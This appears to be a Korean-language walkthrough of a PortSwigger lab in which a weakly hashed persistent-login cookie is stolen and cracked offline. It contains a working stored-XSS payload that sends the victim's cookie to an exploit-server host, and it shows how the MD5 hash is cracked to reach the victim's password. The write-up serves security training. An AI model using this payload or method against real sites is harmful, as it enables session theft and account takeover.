# 오프라인 비밀번호 크래킹

- 원문: [Lab](https://portswigger.net/web-security/authentication/other-mechanisms/lab-offline-password-cracking)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

오프라인 비밀번호 크래킹.

## 풀이

`stay-logged-in` 쿠키가 `Base64(username + ':' + md5(password))` 형식이다. XSS로 피해자 쿠키를 훔쳐 해시를 오프라인 크랙한다.

1. 내 계정의 "Stay logged in" 쿠키 구조를 확인한다(`username:md5해시`).
2. 댓글 저장형 XSS로 피해자 쿠키 탈취:

```html
<script>document.location='//YOUR-EXPLOIT-SERVER-ID.exploit-server.net/'+document.cookie</script>
```

3. 익스플로잇 서버 access log에서 피해자의 `stay-logged-in` 쿠키를 얻어 Burp Decoder로 디코딩:

```
carlos:26323c16d5f4dabff3bb136f2460a943
```

4. MD5 해시를 검색엔진/크래커에 넣으면 비밀번호(`onceuponatime`)가 나온다(실전에선 hashcat).
5. 피해자로 로그인해 계정을 삭제한다.

## 포인트

- 영구 로그인 쿠키에 약한 해시(MD5)를 넣으면 탈취 후 오프라인 크래킹으로 평문 비밀번호 복원.
